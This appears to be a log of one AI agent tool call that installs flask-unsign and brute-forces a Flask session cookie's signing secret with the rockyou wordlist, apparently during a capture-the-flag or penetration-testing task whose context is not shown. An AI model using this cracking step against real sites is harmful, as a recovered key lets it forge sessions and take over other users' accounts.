# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"pip3 install --quiet flask-unsign 2\u003e\u00261 | tail -2\nflask-unsign --unsign --cookie 'eyJ1c2VyX2lkIjoxMDAzMn0.aw0fTQ.mq7GbaKMm6zmPjTu0bAf-UNIIiI' --wordlist /usr/share/wordlists/rockyou.txt 2\u003e\u00261 | tail -5 || echo NO_ROCKYOU","timeout":300},"identifier":"flask_unsign_crack"}
```

